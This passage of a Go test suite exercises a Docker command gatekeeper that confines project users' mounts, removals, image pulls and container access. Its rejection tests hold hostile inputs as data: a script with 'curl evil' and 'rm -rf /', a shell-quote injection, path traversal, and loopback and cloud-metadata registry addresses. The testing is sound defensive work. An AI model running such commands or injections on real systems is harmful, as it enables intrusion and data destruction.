	if _, err := Decide([]string{"run", "-v", tree + "/out:/o", "util:1", "sh", "-c", "tar script", "sh", "mnt", "data", "f.zst", "1:2"}, testPolicy, testDaemon, host, testKnown); err == nil {
		t.Error("a link out of its tree went through")
	}
	// A removal in its tree is its own to do.
	a, err = decide(t, "run", "-v", tree+"/snapshots:/s", "util:1", "rm", "-rf", "/s/.clone")
	if err != nil || len(a.Docker) != 0 || !slices.Equal(a.Remove, []string{tree + "/snapshots/.clone"}) {
		t.Errorf("a removal: %+v, %v", a, err)
	}
	// Whether its tree takes reflinks: no.
	a, err = decide(t, "run", "-v", "/space/mnt/shop-prod:/m/mnt:ro", "-v", tree+"/snapshots/.clone:/c", "util:1", "sh", "-c", "probe", "sh", "/m/mnt/data")
	if err != nil || a.Exit != 1 || len(a.Docker) != 0 {
		t.Errorf("a reflink probe: %+v, %v", a, err)
	}
	// A restore holds nothing at all.
	a, err = decide(t, "run", "--name", "shop-prod-x", "-v", tree+"/s/data:/s:ro", "-v", tree+"/s/fifo:/o", "util:1", "sh", "-c", "restore script", "sh", "f.zst")
	if err != nil || a.Stream == nil {
		t.Fatalf("a restore: %+v, %v", a, err)
	}
	if a.Stream.From != tree+"/s/data/f.zst" || a.Stream.To != tree+"/s/fifo/tar" {
		t.Errorf("its ends: %+v", a.Stream)
	}
	if strings.Contains(strings.Join(a.Stream.Docker, " "), tree) || !slices.Contains(a.Stream.Docker, "ALL") || !strings.Contains(strings.Join(a.Stream.Docker, " "), " --pull never ") {
		t.Errorf("its container: %q", a.Stream.Docker)
	}
}

// The util image comes from the door's Dockerfile, whatever arrives on stdin.
func TestDecideBuildsItsOwnDockerfile(t *testing.T) {
	t.Parallel()
	a, err := decide(t, "build", "-q", "--pull", "--no-cache", "-t", "util:1", "-")
	if err != nil {
		t.Fatal(err)
	}
	if a.Stdin != testKnown.Dockerfile {
		t.Errorf("builds from %q", a.Stdin)
	}
}

// A clone's real script, whose names come from a project's labels.
func TestCloneScriptForm(t *testing.T) {
	t.Parallel()
	good := "set -e\nmkdir -p /c/mnt /c/volumes\ncp -a --reflink=always '/m/mnt/data' '/c/mnt/' || cp -a --reflink=always '/m/mnt/data' '/c/mnt/'\nmkdir -p '/c/volumes/db'\ncp -a --reflink=always '/m/volumes/db/.' '/c/volumes/db/' || cp -a --reflink=always '/m/volumes/db/.' '/c/volumes/db/'\n"
	if !CloneScriptForm(good) {
		t.Error("its own form is refused")
	}
	for _, bad := range []string{
		"", "set -e\n", "curl evil\n" + good,
		good + "rm -rf /\n",
		strings.Replace(good, "/m/mnt/data", "/m/mnt/../..", 2),
		strings.Replace(good, "data", "x'; evil; '", 1),
		strings.Replace(good, "'/c/mnt/'", "'/etc/'", 1),
	} {
		if CloneScriptForm(bad) {
			t.Errorf("taken: %q", bad)
		}
	}
}

// A removal goes by where the path ends: root's for a clone behind its link, the
// project user's in its tree, and neither anywhere else.
func TestDecideRunRemovals(t *testing.T) {
	t.Parallel()
	snaps := "/home/devopsy-shop/shop/prod/snapshots"
	clones := "/space/clones/shop/abc"
	host := &fakeHost{fakePaths: fakePaths{links: map[string]string{snaps + "/.clone": clones, snaps + "/.clone/1": clones + "/1", snaps + "/out": "/etc"}}}
	run := func(paths ...string) (*Action, error) {
		return Decide(append([]string{"run", "-v", snaps + ":/s", "util:1", "rm", "-rf"}, paths...), testPolicy, testDaemon, host, testKnown)
	}
	a, err := run("/s/.clone/1")
	if err != nil || !slices.Contains(a.Docker, "/s/abc/1") || len(a.Remove) != 0 {
		t.Errorf("a clone by id: %+v, %v", a, err)
	}
	a, err = run("/s/.clone")
	if err != nil || !slices.Contains(a.Docker, "/s/abc") || !slices.Equal(a.Remove, []string{snaps + "/.clone"}) {
		t.Errorf("the clones and their link: %+v, %v", a, err)
	}
	// Two clones in one removal: both go, in one root container.
	host.links[snaps+"/.clone/2"] = clones + "/2"
	a, err = run("/s/.clone/1", "/s/.clone/2")
	if err != nil || !slices.Contains(a.Docker, "/s/abc/1") || !slices.Contains(a.Docker, "/s/abc/2") {
		t.Errorf("two clones: %+v, %v", a, err)
	}
	a, err = run("/s/1.tmp")
	if err != nil || len(a.Docker) != 0 || !slices.Equal(a.Remove, []string{snaps + "/1.tmp"}) {
		t.Errorf("its own: %+v, %v", a, err)
	}
	if a, err = run("/s/out"); err == nil {
		t.Errorf("a link out of its tree: %+v", a)
	}
	// Inside a clone's copy, where the project user's own directories are (CloneDir), no
	// removal goes: only a clone or a take, the door's and a root copy's.
	host.links[snaps+"/.clone/1/mnt/data"] = clones + "/1/mnt/data"
	if a, err = run("/s/.clone/1/mnt/data"); err == nil {
		t.Errorf("a removal inside a clone's copy: %+v", a)
	}
}

// What of the image store is the server's is the admin's: for a project user there is
// nothing to do, nothing was refused for it, and a release says nothing about it, the
// project's own names asked with them removed. Its pruning takes its own claim holds only
// (TestDoorClaimHoldGoesWithTheBookmark).
func TestDecideImagePruneAndOthersDoNothing(t *testing.T) {
	t.Parallel()
	// A name by digest neither, its own hold's included: removing one takes every name of its
	// repository on the image, another user's fetch's not yet bookmarked among them.
	digest := "@sha256:" + strings.Repeat("a", 64)
	for _, argv := range [][]string{{"image", "prune", "-f"}, {"image", "rm", "busybox:1.37"}, {"image", "rm", "other-prod-app"}, {"image", "rm", "shop-prod-web"}, {"image", "rm", "devopsy.internal/blog-prod/web"}, {"image", "rm", "busybox" + digest}, {"image", "rm", "busybox:devopsy-shop-prod-1" + digest}} {
		a, err := decide(t, argv...)
		if err != nil || len(a.Docker) != 0 || a.Exit != 0 || a.DropClaimHolds != (argv[1] == "prune") {
			t.Errorf("%q: %+v, %v", argv, a, err)
		}
	}
	// Another project's hold under a repository this project names (its bookmark on a Docker
	// Hub image under this project's names, mongo-express:devopsy-shop-prod-1 for mongo) is
	// that project's reference count: never this one's to remove, whatever the repository.
	for _, argv := range [][]string{{"image", "rm", "shop-prod-web:devopsy-blog-prod-20260101000000"}, {"image", "rm", "shop-prod-web:latest", "shop-prod-web:devopsy-blog-prod-20260101000000"}} {
		if a, err := decide(t, argv...); err == nil && len(a.Docker) != 0 {
			t.Errorf("%q removes another project's hold: %+v", argv, a)
		}
	}
	// Its own names among the server's: its own go, the others stay.
	a, err := decide(t, "image", "rm", "busybox:1.37", "busybox:devopsy-shop-prod-1", "other-prod-app", "devopsy.internal/shop-prod/app")
	if err != nil || !slices.Equal(a.Docker, []string{"image", "rm", "busybox:devopsy-shop-prod-1", "devopsy.internal/shop-prod/app"}) {
		t.Errorf("its own names among the server's: %+v, %v", a, err)
	}
}

// A read-only copy goes after its container: nothing stays in the door's space.
func TestDecideRunCleansUp(t *testing.T) {
	t.Parallel()
	a, err := decide(t, "run", "-v", "/home/devopsy-shop/shop/prod/stream:/in/stream:ro", "-v", "/space/mnt/shop-prod/data:/mnt/data", "util:1", "sh", "-c", "import script", "sh", "/in/stream", "data", "10001", "10001", "data")
	if err != nil || !slices.Equal(a.Cleanup, []string{"/space/work/in"}) {
		t.Errorf("%+v, %v", a, err)
	}
}

// Names are flat: a project extending this one's name is not this one's.
func TestOwnNameLeavesLongerProjects(t *testing.T) {
	t.Parallel()
	p := Policy{Project: "shop", Others: []string{"shop-eu", "other", "sh"}}
	for name, want := range map[string]bool{"shop-prod": true, "shop-eu": false, "shop-eu-prod": false, "shop-eur-prod": true, "other-prod": false, "shop": false} {
		if p.OwnName(name) != want {
			t.Errorf("%s: want %v", name, want)
		}
	}
}

// A bare word as a --mount's source is checked too, and stays one word: put back into a
// --mount with more after its name, Docker would take the last source, the host's /etc
// here, rw, in a root util container (Docker takes
// `type=bind,source=shop-x,source=/etc,target=/mnt`).
func TestDecideRunBareSourceStaysOnePath(t *testing.T) {
	t.Parallel()
	for _, kind := range []string{"bind", "volume"} {
		v := "type=" + kind + `,"source=shop-x,source=/etc",target=/mnt`
		if a, err := decide(t, "run", "--mount", v, "util:1", "sh", "-c", "own script"); err == nil {
			t.Errorf("%s: a second source reaches docker: %q", kind, a.Docker)
		}
	}
}

// A ps lets no filter of the caller's reach docker, `-fx` no more than `-f x` or `-f=x`:
// `-fid=<another's>` would widen the listing the door's own id filters cut.
func TestDecidePSCutsAShortFilter(t *testing.T) {
	t.Parallel()
	a, err := decide(t, "ps", "-a", "-fid=victim", "--format", "{{json .}}")
	if err != nil {
		return
	}
	for _, arg := range a.Docker {
		if strings.Contains(arg, "victim") {
			t.Errorf("another's id reaches docker: %q", a.Docker)
		}
	}
}

// A sync's receive holds the one entry or volume it writes, mounted alone, with no network:
// what the parent's daemon serves cannot replace the entry, a file entry is the file itself
// written in place, and what it wrote comes back to the project user (Regrant).
func TestDecideRunReceive(t *testing.T) {
	t.Parallel()
	for _, tt := range []struct {
		argv    []string
		regrant string
	}{
		{receive("/space/mnt/shop-prod/data:/mnt/data", "devopsy::data/", "/mnt/data/"), "/space/mnt/shop-prod/data"},
		{receive("/space/mnt/shop-prod/app.ini:/mnt/app.ini", "--inplace", "devopsy::app.ini/app.ini", "/mnt/app.ini"), "/space/mnt/shop-prod/app.ini"},
		{receive("shop-prod_db:/vol/db", "devopsy::db/", "/vol/db/"), ""},
	} {
		a, err := decide(t, tt.argv...)
		if err != nil {
			t.Errorf("%q: %v", tt.argv, err)
			continue
		}
		if !strings.Contains(strings.Join(a.Docker, " "), "--network none") || len(a.Entries) != 0 || (tt.regrant != "") != slices.Contains(a.Regrant, tt.regrant) {
			t.Errorf("%q: %q, entries %+v, regrant %q", tt.argv, a.Docker, a.Entries, a.Regrant)
		}
	}
	// A file entry written other than in place, into its directory, or a directory into a file.
	for _, argv := range [][]string{
		receive("/space/mnt/shop-prod/app.ini:/mnt/app.ini", "devopsy::app.ini/app.ini", "/mnt/app.ini"),
		receive("/space/mnt/shop-prod/app.ini:/mnt/app.ini", "--inplace", "devopsy::app.ini/app.ini", "/mnt/app.ini/"),
		receive("/space/mnt/shop-prod/data:/mnt/data", "devopsy::data/", "/mnt/data"),
		receive("shop-prod_db:/vol/db", "devopsy::db/db", "/vol/db"),
	} {
		if a, err := decide(t, argv...); err == nil {
			t.Errorf("%q: %q", argv, a.Docker)
		}
	}
}

// An rsync that names a whole mnt gets only the entry it writes: what it copies cannot
// leave a link at the top, where a bind's source goes by.
func TestDecideRunNarrowsAnRsync(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name string
		argv []string
		want string
		file bool
	}{
		{"a local entry", []string{"run", "-v", "/space/mnt/shop-prod:/src:ro", "-v", "/space/mnt/shop-dev:/dst", "util:1", "rsync", "-a", "/src/data/", "/dst/data/"}, "type=bind,source=/space/mnt/shop-dev/data,target=/dst/data", false},
		{"a local file", []string{"run", "-v", "/space/mnt/shop-prod:/src:ro", "-v", "/space/mnt/shop-dev:/dst", "util:1", "rsync", "-a", "--inplace", "/src/app.ini", "/dst/"}, "type=bind,source=/space/mnt/shop-dev/app.ini,target=/dst/app.ini", true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			a, err := decide(t, tt.argv...)
			if err != nil {
				t.Fatal(err)
			}
			if !slices.Contains(a.Docker, tt.want) {
				t.Errorf("no %q in %q", tt.want, a.Docker)
			}
			if len(a.Entries) != 1 || a.Entries[0].File != tt.file {
				t.Errorf("entries %+v", a.Entries)
			}
		})
	}
	// A file by a local rsync with no --inplace.
	for _, argv := range [][]string{
		{"run", "-v", "/space/mnt/shop-prod:/src:ro", "-v", "/space/mnt/shop-dev:/dst", "util:1", "rsync", "-a", "/src/app.ini", "/dst/"},
	} {
		if a, err := decide(t, argv...); err == nil {
			t.Errorf("%q: %q", argv, a.Docker)
		}
	}
}

// An image is this project's when only it writes one of its names (a build of its own, a
// hold of its own), or when it claimed it: pulled with its own registry logins, the id
// recorded. Any other is claimed first, whatever the request (an inspect, a tag's source,
// a pull), so another project's image, built or pulled with that project's logins, is
// never this one's by being on disk: an inspect would read its Env, a tag would make it a
// hold of this project's. A claim may not write another project's hold.
//
// A plain name is read only by the record of the project's last claim of it (Policy.Names),
// by that image's digest, whatever the server's own name holds: another's image (the deploy
// user's pull of the same tag), nothing, or an older image the project claimed, which would
// beat its newer claim. A name the record lacks is claimed, even on an image the project owns.
func TestDecideImagesItsOwnOrClaimed(t *testing.T) {
	t.Parallel()
	p := testPolicy
	p.Others = []string{"blog"}
	p.Images = []string{"sha256:eee", "sha256:ee1", "sha256:ee2", "sha256:ee3", "sha256:ee4"}
	p.Names = map[string]string{
		"postgres:16": "sha256:eee", "nginx:1.27": "sha256:ee1", "registry.example.com/shop/app:1": "sha256:ee2",
		"registry.example.com/shop/multi@sha256:1dx": "sha256:ee3",
		// Stale: an id the project no longer claims, and an image gone.
		"nginx:1.26": "sha256:zzz", "busybox@sha256:b0b": "sha256:zzz", "registry.example.com/gone:1": "sha256:ee4",
	}
	claims := func(argv ...string) []string {
		t.Helper()
		a, err := Decide(argv, p, testDaemon, &fakeHost{}, testKnown)
		if err != nil {
			t.Fatalf("%q: %v", argv, err)
		}
		return a.Claims
	}
	for _, image := range []string{"devopsy.internal/shop-prod/web", "devopsy.internal/shop-prod/web:latest", "sha256:aaa", "busybox:devopsy-shop-prod-20240101000000", "sha256:bbb", "postgres:16", testKnown.Image} {
		if c := claims("image", "inspect", "--format", "{{.Id}}", image); len(c) != 0 {
			t.Errorf("its own %s claimed: %v", image, c)
		}
		if c := claims("tag", image, "busybox:devopsy-shop-prod-20240101000001"); len(c) != 0 {
			t.Errorf("a tag of its own %s claimed: %v", image, c)
		}
	}
	// (Another project's build name or hold is refused outright: TestClaimWritesNoHoldAndNoBuildName.)
	for _, image := range []string{"registry.example.com/blog/private:1", "nginx:1", "shop-prod-web", "blog-prod-web", "postgres:15"} {
		if c := claims("image", "inspect", image); !slices.Equal(c, []string{image}) {
			t.Errorf("another's or nobody's %s answered unclaimed: %v", image, c)
		}
		if c := claims("tag", image, "busybox:devopsy-shop-prod-20240101000001"); !slices.Equal(c, []string{image}) {
			t.Errorf("a tag of %s, unclaimed: %v", image, c)
		}
	}
	// An id it does not own, another's or none, is no image to it, as Docker says of one gone:
	// no registry serves an id to claim, and a refusal of one that is there would say another's
	// image is on the server. A removal asking after an image Docker deleted with its last tag
	// reads it as gone.
	for _, image := range []string{"sha256:ccc", "sha256:fff", "sha256:0123", "sha256:abd", "sha256:ab1", "sha256:" + strings.Repeat("9", 64)} {
		for _, argv := range [][]string{{"image", "inspect", "--format", "{{.Id}}", image}, {"tag", image, "busybox:devopsy-shop-prod-20240101000001"}} {
			a, err := Decide(argv, p, testDaemon, &fakeHost{}, testKnown)
			if err != nil || len(a.Docker) != 0 || len(a.Claims) != 0 || a.Exit != 1 || !strings.Contains(a.Said, "No such image: "+image) {
				t.Errorf("%q: %+v (%v)", argv, a, err)
			}
		}
	}
	if c := claims("pull", "-q", "postgres:16"); !slices.Equal(c, []string{"postgres:16"}) {
		t.Errorf("a pull is a claim: %v", c)
	}
	// By the record: the server's name on another's image, or on none, and the name asked in
	// another spelling of it.
	for image, id := range map[string]string{
		"nginx:1.27": "sha256:ee1", "docker.io/library/nginx:1.27": "sha256:ee1", "registry.example.com/shop/app:1": "sha256:ee2", "postgres:16": "sha256:eee",
		// A pin by an index's digest, with its tag and without.
		"registry.example.com/shop/multi:2@sha256:1dx": "sha256:ee3", "registry.example.com/shop/multi@sha256:1dx": "sha256:ee3",
	} {
		for _, argv := range [][]string{{"image", "inspect", "--format", "{{.Id}}", image}, {"tag", image, "busybox:devopsy-shop-prod-20240101000001"}} {
			a, err := Decide(argv, p, testDaemon, &fakeHost{}, testKnown)
			if err != nil || len(a.Claims) != 0 || !slices.Contains(a.Docker, id) || slices.Contains(a.Docker, image) {
				t.Errorf("%q, by the record %s: %+v (%v)", argv, id, a, err)
			}
		}
	}
	// What the door reads a name by: a pin with no name in the record as it is, and a name
	// whose recorded id the project no longer claims none, as one the record lacks.
	for image, want := range map[string]string{"busybox@sha256:abc": "busybox@sha256:abc", "nginx:1.26": "", "busybox@sha256:b0b": "", "nginx:1": "", "registry.example.com/shop/multi:2@sha256:1dx": "registry.example.com/shop/multi@sha256:ee3"} {
		if got, own := p.ImageRef(image, testKnown); got != want || own {
			t.Errorf("%s is read by %q (own %v), want %q", image, got, own, want)
		}
	}
	// The pull verb's skip under pull_policy missing goes by the record too, and a recorded
	// image gone is the project's no more.
	for image, owned := range map[string]bool{"nginx:1.27": true, "registry.example.com/shop/app:1": true, "postgres:15": false, "nginx:1": false, "registry.example.com/gone:1": false, "registry.example.com/shop/multi@sha256:1dx": true} {
		if got := p.OwnsImage(testDaemon, image, testKnown); got != owned {
			t.Errorf("%s the project's: %v, want %v", image, got, owned)
		}
	}
	// A tag's source this project owns by its image (claimed, or named by a hold of its
	// own) goes to Docker by the id the door read: the name is anyone's on the server to
	// move before the tag, which would make another's image a hold of this project's. A name
	// only this project writes stays as it is. (A claimed source goes by the digest its
	// claim got, the door's to put in: TestDoorClaimActsByDigest.)
	for image, want := range map[string]string{"postgres:16": "sha256:", "devopsy.internal/shop-prod/web": "devopsy.internal/shop-prod/web"} {
		a, err := Decide([]string{"tag", image, "busybox:devopsy-shop-prod-20240101000001"}, p, testDaemon, &fakeHost{}, testKnown)
		if err != nil || len(a.Docker) != 3 || !strings.HasPrefix(a.Docker[1], want) || a.Docker[1] == "postgres:16" {
			t.Errorf("a tag of its own %s tags %v (%v)", image, a, err)
		}
		// An inspect reads its configuration (Env, build arguments) by the same id, for the
		// same reason.
		a, err = Decide([]string{"image", "inspect", "--format", "{{json .}}", image}, p, testDaemon, &fakeHost{}, testKnown)
		if err != nil || len(a.Claims) != 0 || !strings.HasPrefix(a.Docker[len(a.Docker)-1], want) || slices.Contains(a.Docker, "postgres:16") {
			t.Errorf("an inspect of its own %s reads %v (%v)", image, a, err)
		}
	}
	// A tag puts a hold of its own (a release's bookmark, which a record tags) on an image of
	// its own, never a name another reads, nor its build's plain name, the door's build to
	// write.
	if _, err := Decide([]string{"tag", "sha256:aaa", "devopsy.internal/shop-prod/web"}, p, testDaemon, &fakeHost{}, testKnown); err == nil {
		t.Error("a tag onto its build's plain name")
	}
	// Its own hold then holds the image, replacing its claim's (Unclaim), unless it is its
	// claim's hold itself.
	for target, unclaim := range map[string]bool{"devopsy.internal/shop-prod/web:devopsy-shop-prod-20240101000001": true, "busybox:devopsy-shop-stage-1": true, "busybox:devopsy-shop-claim.abababababab": false} {
		a, err := Decide([]string{"tag", "sha256:aaa", target}, p, testDaemon, &fakeHost{}, testKnown)
		if err != nil || (a.Unclaim == target) != unclaim || !unclaim && a.Unclaim != "" {
			t.Errorf("a tag onto its own %s: %+v, %v", target, a, err)
		}
	}
	for _, argv := range [][]string{
		{"tag", "sha256:aaa", "shop-prod-web"},
		{"tag", "sha256:aaa", "devopsy.internal/blog-prod/web"},
		{"tag", "sha256:aaa", "devopsy.internal/shop-prod/web:devopsy-blog-prod-1"},
		{"pull", "-q", "registry.example.com/x:devopsy-blog-prod-20240101000000"},
		{"image", "inspect", "busybox:devopsy-blog-prod-20240101000000"},
		{"tag", "busybox:devopsy-blog-prod-20240101000000", "busybox:devopsy-shop-prod-20240101000001"},
		{"tag", "--help", "busybox:devopsy-shop-prod-20240101000001"},
		{"image", "inspect", "--help"},
	} {
		if a, err := Decide(argv, p, testDaemon, &fakeHost{}, testKnown); err == nil {
			t.Errorf("%q: taken: %+v", argv, a)
		}
	}
}

// No pull writes a name the door takes for one a project alone writes (OwnRef): a hold, any
// project's (its rollback and restart run it by name), and a build's name under
// devopsy.internal, this project's own included. A pull lands where a registry's manifest
// points, and Docker fetches no layer it holds, so a registry naming another project's
// layers would make that image this project's by its name, with no claim and no proof. A
// claim (its pull, an inspect, a tag's source, a start) and compose's pull verb refuse them
// alike. Any other name is a registry's (no build is named so, DoorBuild): a project named
// mongo does not make mongo-express:1 its own, and another project claims it.
func TestNoPullWritesAHoldOrABuildName(t *testing.T) {
	t.Parallel()
	p := testPolicy
	p.Others = []string{"blog"}
	for _, ref := range []string{
		"devopsy.internal/blog-prod/web", "devopsy.internal/blog-prod/web:latest", "registry.example.com/x:devopsy-blog-prod-20240101000000",
		"evil.example.com/x:devopsy-shop-prod-1", "busybox:devopsy-shop-prod-20240101000000",
		"devopsy.internal/shop-prod/web", "devopsy.internal/shop-prod/web:devopsy-shop-prod-1",
	} {
		argvs := [][]string{{"pull", "-q", ref}}
		if !p.OwnRef(ref) {
			argvs = append(argvs, []string{"image", "inspect", ref}, []string{"tag", ref, "busybox:devopsy-shop-prod-20240101000001"})
		}
		for _, argv := range argvs {
			if a, err := Decide(argv, p, testDaemon, &fakeHost{}, testKnown); err == nil {
				t.Errorf("%q: taken, a pull writing a name taken as a project's own: %+v", argv, a)
			}
		}
		// Compose's pull verb: another's refused, one of its own left out (PlanPull): it
		// writes neither.
		file := parse(t, `{"name":"shop-prod","services":{"web":`+safe(``)+`}}`)
		web := file["services"].(map[string]any)["web"].(map[string]any)
		web["image"] = ref
		if errs := CheckFile(file, p, "pull", &fakePaths{}); len(errs) == 0 {
			if pull, err := PlanPull(file, []string{"web"}, []string{"pull"}, p); err != nil || len(pull.Images) == 0 {
				continue
			}
			t.Errorf("compose's pull of %s is taken", ref)
		}
	}
	// The controls: a registry's name is claimed, under a project's name or not, and blog's
	// own build name is blog's to read.
	for _, ref := range []string{"postgres:16", "blog-prod-web", "blog-express:1", "evil.example.com/x:1"} {
		if a, err := Decide([]string{"pull", "-q", ref}, p, testDaemon, &fakeHost{}, testKnown); err != nil || len(a.Claims) != 1 {
			t.Errorf("the control, a registry's %s: %v, %+v", ref, err, a)
		}
	}
	blog := Policy{Project: "blog", User: "devopsy-blog", Space: "/space", Tree: "/home/devopsy-blog/blog", Others: []string{"shop"}}
	if a, err := Decide([]string{"image", "inspect", "devopsy.internal/blog-prod/web"}, blog, testDaemon, &fakeHost{}, testKnown); err != nil || len(a.Claims) != 0 {
		t.Errorf("the control, blog's own build for blog: %v, %+v", err, a)
	}
}

// A pull or a login names no registry on the server's own loopback, link-local or metadata
// addresses: Docker's daemon, root outside the project users' firewall, would contact it for
// that project user, and its answers (a port open or not, an error page) come back. Any other
// host is a registry's, a private address included (one on the server's own bridge, or
// another server's). Each is read as Docker and a C resolver read it: a first part with a
// capital is a registry's host (Localhost/x), a host is the same in any case (LOCALHOST), and a
// name inet_aton reads as an address (127.1, 0x7f.1, 0x7f000001, 127.0.0.0x1) is that address.
// By digest too: a digest writes no name, but the daemon still contacts its host.
func TestNoRegistryOfTheServersOwn(t *testing.T) {
	t.Parallel()
	for _, ref := range []string{
		"127.0.0.1:5000/x:1", "localhost:5000/x", "localhost/x", "reg.localhost/x", "[::1]:5000/x",
		"169.254.169.254/latest:1", "[fe80::1]:5000/x", "[::ffff:127.0.0.1]:5000/x", "[fd00:ec2::254]/x", "[fd00:42::42]/x",
		"100.100.100.200/x", "168.63.129.16/x", "127.1:5000/x", "0x7f.1/x", "0.0.0.0:5000/x",
		"0177.0.0.1:5000/x", "LOCALHOST:5000/x:1", "Localhost/x:1", "reg.LocalHost:5000/x", "0x7f000001:5000/x",
		"127.0.0.0x1:5000/x", "0x7f.0.0.0x1:5000/x", "0xa9fea9fe:5000/x", "169.254.169.0xfe:5000/x", "0X7F000001:5000/x",
	} {
		// By digest too, which writes no name but still has the daemon contact the host, and
		// through compose's pull verb, which hands the reference to the daemon as it is.
		file := parse(t, `{"name":"shop-prod","services":{"web":`+safe(``)+`}}`)
		file["services"].(map[string]any)["web"].(map[string]any)["image"] = ref + testDigest
		if errs := CheckFile(file, testPolicy, "pull", &fakePaths{}); len(errs) == 0 {
			t.Errorf("compose's pull of %s is taken", ref+testDigest)
		}
		for _, r := range []string{ref, ref + testDigest} {
			if err := testPolicy.Claimable(r); err == nil {
				t.Errorf("a pull of %s is taken", r)
			}
		}
	}
	for _, ref := range []string{
		"registry.example.com/x:1", "10.0.0.5:5000/x", "172.17.0.1:5003/x", "nginx:1", "ghcr.io/x/y:1", "library/2130706433:1",
		"Registry.Example.com/x:1", "0x7f.example.com:5000/x", "registry.example.com/x" + testDigest,
	} {
		if err := testPolicy.Claimable(ref); err != nil {
			t.Errorf("a pull of %s: %v", ref, err)
		}
	}
}

const testDigest = "@sha256:0000000000000000000000000000000000000000000000000000000000000000"

// idDaemon is a daemon that, as Docker does, takes a container by a name or a prefix of its id
// and answers with its full id.
type idDaemon struct{ fakeDaemon }

const mineID = "4f1c9e0a7b2d4f1c9e0a7b2d4f1c9e0a7b2d4f1c9e0a7b2d4f1c9e0a7b2d4f1c"

func (d idDaemon) Inspect(target string) (string, map[string]string, error) {
	if target == "4f1" || target == mineID {
		target = "mine"
	}
	_, labels, err := d.fakeDaemon.Inspect(target)
	if err != nil {
		return "", nil, err
	}
	return mineID, labels, nil
}

// A container request (inspect, rm, the sync daemon's exec) goes to Docker by the full id the
// door's check read, never the caller's word: a name or an id's prefix Docker would read anew,
// another project's container by then (the first gone, a new id under the same prefix), whose
// environment an inspect would show and a rm -f remove.
func TestDecideActsOnTheContainerItRead(t *testing.T) {
	t.Parallel()
	d := idDaemon{testDaemon}
	for _, argv := range [][]string{
		{"inspect", "--format", "{{json .Config.Env}}", "4f1"},
		{"inspect", "mine"},
		{"rm", "-f", "4f1"},
		{"rm", "mine"},
		slices.Concat([]string{"exec", "-i", "4f1"}, DaemonServe),
	} {
		a, err := Decide(argv, testPolicy, d, &fakeHost{}, testKnown)
		if err != nil {
			t.Errorf("%q: %v", argv, err)
			continue
		}
		if !slices.Contains(a.Docker, mineID) || slices.Contains(a.Docker, "4f1") || slices.Contains(a.Docker, "mine") {
			t.Errorf("%q: Docker resolves the caller's word again: %q", argv, a.Docker)
		}
	}
}

// A claim takes only a name of Docker's (images.IsReference): buildx's imagetools reads
// `oci-layout://<path>:<tag>` as a local layout as the deploy user, so a pull, an inspect or a
// tag's source naming one is refused before anything runs.
func TestClaimableTakesOnlyADockerReference(t *testing.T) {
	t.Parallel()
	layout := "oci-layout:///srv/space/work/blog-123/layout:claim"
	if err := testPolicy.Claimable(layout); err == nil {
		t.Errorf("Claimable takes %s", layout)
	}
	for _, argv := range [][]string{
		{"pull", "-q", layout},
		{"image", "inspect", layout},
		{"tag", layout, "busybox:devopsy-shop-prod-20240101000000"},
	} {
		if a, err := decide(t, argv...); err == nil {
			t.Errorf("%q: not refused, claims %q", argv, a.Claims)
		}
	}
}

// A project's claim hold, <repo>:devopsy-<project>-claim.<12 hex> (images.ClaimHold), is one of
// the names only it writes (OwnRef), so a destroy of the project's user, which removes by
// OwnRef, takes its claim holds with its bookmarks; another project's are not.
func TestOwnRefTakesItsClaimHolds(t *testing.T) {
	t.Parallel()
	p := Policy{Project: "shop", User: "devopsy-shop", Others: []string{"shop-eu", "blog"}}
	if hold := images.ClaimHold("busybox", "shop", "sha256:0123456789abcdef"); !p.OwnRef(hold) {
		t.Errorf("its claim hold %s is not its own", hold)
	}
	for _, project := range []string{"blog", "shop-eu"} {
		if hold := images.ClaimHold("busybox", project, "sha256:0123456789abcdef"); p.OwnRef(hold) {
			t.Errorf("%s's claim hold %s is shop's", project, hold)
		}
	}
}

// Every request Decide lets through names what it comes to, from its closed list (Class): set
// by the branch that decided it, a util container's by its form, never by the caller's words,
// those that only read classed so (activity.DoorClassReads), so a request whose class is
// forgotten is written rather than taken for a read. What it acts on is read where Decide read
// it: a container's compose name by its labels, a mount's by its path, a directory of the tree
// by its real path, and a clone as of no one name.
func TestDecideClassesEachRequest(t *testing.T) {
	t.Parallel()
	entry := "/space/mnt/shop-prod/data"
	read := activity.DoorRead
	for _, c := range []struct {
		argv     []string
		class    string
		names    []string
		unplaced bool
	}{
		{[]string{"version"}, read, nil, false},
		{[]string{"ps", "-q", "--no-trunc"}, read, nil, false},
		{[]string{"inspect", "mine"}, read, nil, false},
		{[]string{"network", "inspect", "traefik"}, read, nil, false},
		{[]string{"volume", "inspect", "shop-prod_data"}, read, nil, false},
		{[]string{"image", "inspect", "busybox:1.37"}, read, nil, false},
		{[]string{"image", "rm", "busybox:devopsy-shop-prod-1"}, activity.DoorImageRemoved, nil, false},
		{[]string{"image", "prune", "-f"}, activity.DoorClaimsDropped, nil, false},
		{[]string{"tag", "sha256:abc", "busybox:devopsy-shop-prod-20260101"}, read, nil, false},
		{[]string{"tag", "postgres:16", "busybox:devopsy-shop-prod-20260101"}, activity.DoorHoldTagged, nil, false},
		{[]string{"pull", "-q", "nginx:1.27"}, activity.DoorPulled, nil, false},
		{[]string{"volume", "create", "--label", "com.docker.compose.project=shop-prod", "--label", "com.docker.compose.volume=db", "shop-prod_db"}, activity.DoorVolumeMade, []string{"shop-prod"}, false},
		{[]string{"rm", "-f", "mine"}, activity.DoorRemoved, []string{"shop-prod"}, false},
		{[]string{"exec", "-i", "task", "rsync", "--server", "--daemon", "--config=/tmp/rsyncd.conf", "."}, activity.DoorServed, []string{"shop-dev"}, false},
		{[]string{"build", "-q", "-t", "util:1", "-"}, activity.DoorUtilBuilt, nil, false},
		{[]string{"run", "--rm", "--name", "devopsy-owners-shop-prod-1", "--label", "devopsy.env=shop-prod", "--network", "none",
			"--mount", "type=bind,source=" + entry + ",target=/mnt/data", "util:1", "sh", "-c", "own script", "sh", "data", "10001:10001"}, activity.DoorFormClass("owners"), []string{"shop-prod", "shop-prod"}, false},
		{[]string{"run", "--mount", "type=bind,source=" + entry + ",target=/x/data,readonly", "-v", "shop-prod_db:/x/db:ro", "util:1", "sh", "-c", "export script", "sh", "data", "db"}, activity.DoorFormClass("export"), []string{"shop-prod", "shop-prod"}, false},
